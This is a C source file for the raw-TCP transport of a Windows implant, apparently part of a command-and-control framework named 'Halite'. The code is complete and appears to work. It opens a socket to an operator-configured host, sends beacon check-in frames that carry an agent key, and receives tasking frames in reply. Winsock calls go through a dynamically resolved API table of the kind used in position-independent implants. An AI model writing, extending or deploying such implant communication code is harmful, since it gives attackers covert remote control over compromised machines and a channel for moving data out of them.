#include <winsock2.h> /* must precede windows.h (pulled in via implant.h) */
#include <ws2tcpip.h>

#include "tcp.h"
#include "pic_api.h"
#include "pic_alloc.h"
#include "transport.h"
#include "util.h"
#include "wire.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * Minimal one-shot raw-TCP client: one connection per check-in, the whole
 * Halite frame (9-byte header + TLV stream) sent verbatim, the response frame
 * read the same way. No HTTP parsing — the server side is a bare accept
 * loop (ListenerManager kind "tcp"). The agent key rides in the frame
 * itself (CI_KEY / identity_put), since there are no headers to carry it.
 *
 * Networking deliberately mirrors http.c: Winsock initialized once per
 * process (net_wsa_init), blocking connect with send/recv timeouts.
 */

/* Receives exactly len bytes, or -1 on socket error/close/timeout. Each
 * recv is bounded by SO_RCVTIMEO set at socket creation. */
static int recv_exact(SOCKET s, void *out, size_t len)
{
    size_t got = 0;
    char *p = (char *)out;
    while (got < len) {
        int n = api.recv(s, p + got, (int)(len - got), 0);
        if (n > 0) {
            got += (size_t)n;
        } else if (n == 0) {
            return -1; /* orderly shutdown mid-frame */
        } else {
            int err = api.WSAGetLastError();
            if (err == WSAEINTR) {
                continue;
            }
            return -1; /* includes WSAETIMEDOUT / WSAEWOULDBLOCK */
        }
    }
    return 0;
}

/* send() on a blocking socket may transfer fewer bytes than requested;
 * loop until the whole frame is out, resuming after WSAEINTR. Returns 0 on
 * success, -1 on error (the beacon loop retries the whole check-in). */
static int send_all(SOCKET s, const void *data, size_t len)
{
    const char *p = (const char *)data;
    size_t sent = 0;
    while (sent < len) {
        int n = api.send(s, p + sent, (int)(len - sent), 0);
        if (n < 0) {
            if (api.WSAGetLastError() == WSAEINTR) {
                continue;
            }
            return -1;
        }
        if (n == 0) {
            return -1; /* a blocking send only returns 0 when len == 0 */
        }
        sent += (size_t)n;
    }
    return 0;
}

static int tcp_post(const implant_config *cfg, const void *body,
                    size_t body_len, const char *agent_key,
                    transport_response *resp)
{
    (void)agent_key; /* the key rides in the frame, not a header */

    /* Winsock is up: the beacon loop called the vtable's init() once - but
     * a failed init is not fatal, so re-check the slots before use. */
    if (!net_ws_ok()) {
        debug_log("tcp: ws2_32 slots unresolved");
        return -1;
    }
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = api.htons((unsigned short)cfg->port);
    api.inet_pton(AF_INET, cfg->host, &addr.sin_addr);

    SOCKET s = api.socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) {
        debug_log("tcp: socket() failed (err=%d)", api.WSAGetLastError());
        return -1;
    }

    /* Bound connect/send/recv; a stalled handshake surfaces as a WSA error
     * instead of hanging the beacon loop forever. */
    DWORD timeout = IMPLANT_NET_TIMEOUT;
    api.setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (const char *)&timeout, sizeof(timeout));
    api.setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout, sizeof(timeout));

    int rc = -1;
    debug_log("tcp: connecting to %s:%d ...", cfg->host, cfg->port);
    if (api.connect(s, (struct sockaddr *)&addr, sizeof(addr)) == 0) {
        debug_log("tcp: connected");
        if (send_all(s, body, body_len) != 0) {
            debug_log("tcp: send failed (err=%d)", api.WSAGetLastError());
        } else {
            debug_log("tcp: frame sent (%lu bytes)", (unsigned long)body_len);
            /* Response: one whole frame, header first (the declared body
             * length tells us how much more to read). */
            unsigned char header[WIRE_HEADER_LEN];
            transport_response out = {0, NULL, 0};
            if (recv_exact(s, header, sizeof(header)) != 0) {
                debug_log("tcp: response header recv failed (err=%d)",
                          api.WSAGetLastError());
            } else if (header[0] != WIRE_MAGIC_0 || header[1] != WIRE_MAGIC_1 ||
                       header[2] != WIRE_MAGIC_2) {
                debug_log("tcp: response has bad magic");
            } else if (header[3] != WIRE_VERSION) {
                debug_log("tcp: response wire version %u", header[3]);
            } else {
                uint32_t resp_len = (uint32_t)header[5] |
                                    ((uint32_t)header[6] << 8) |
                                    ((uint32_t)header[7] << 16) |
                                    ((uint32_t)header[8] << 24);
                if (resp_len > IMPLANT_MAX_RESPONSE) {
                    debug_log("tcp: response too large (%u bytes)", resp_len);
                } else {
                    /* Hand the WHOLE frame (9-byte header + body) up:
                     * handle_checkin_response runs wire_frame_parse on
                     * resp->body, which requires the header - the same
                     * convention as the http/dns transports (one frame per
                     * body). Stripping the header here made every response
                     * look malformed, so the issued agent id/key were never
                     * applied and the server re-registered on each check-in. */
                    size_t total = (size_t)resp_len + WIRE_HEADER_LEN;
                    char *buf = (char *)xmalloc(total + 1);
                    if (!buf) {
                        debug_log("tcp: out of memory for response frame");
                    } else {
                        memcpy(buf, header, WIRE_HEADER_LEN);
                        if (resp_len > 0 &&
                            recv_exact(s, buf + WIRE_HEADER_LEN,
                                       resp_len) != 0) {
                            debug_log("tcp: response body recv failed (err=%d)",
                                      api.WSAGetLastError());
                            xfree(buf);
                        } else {
                            buf[total] = '\0';
                            /* Raw frames carry no status code: a well-formed
                             * response frame IS the acknowledgment. */
                            out.status = 200;
                            out.body = buf;
                            out.body_len = total;
                            debug_log("tcp: response received (%u bytes, kind %u)",
                                      resp_len, header[4]);
                            rc = 0;
                        }
                    }
                }
            }
            *resp = out;
        }
    } else {
        debug_log("tcp: connect to %s:%d failed (err=%d)", cfg->host,
                  cfg->port, api.WSAGetLastError());
    }

    api.closesocket(s);
    return rc;
}

static void tcp_free_response(transport_response *resp)
{
    if (resp) {
        xfree(resp->body);
        resp->body = NULL;
        resp->body_len = 0;
        resp->status = 0;
    }
}

/* Unlimited, like HTTP: the raw socket carries whatever the beacon queue
 * holds (the server truncates oversized streams on ingest). */
static size_t tcp_request_limit(void)
{
    return 0;
}

const implant_transport transport_tcp = {
    .name            = "tcp",
    .init            = net_wsa_init,
    .post            = tcp_post,
    .free_response   = tcp_free_response,
    .request_limit   = tcp_request_limit,
};
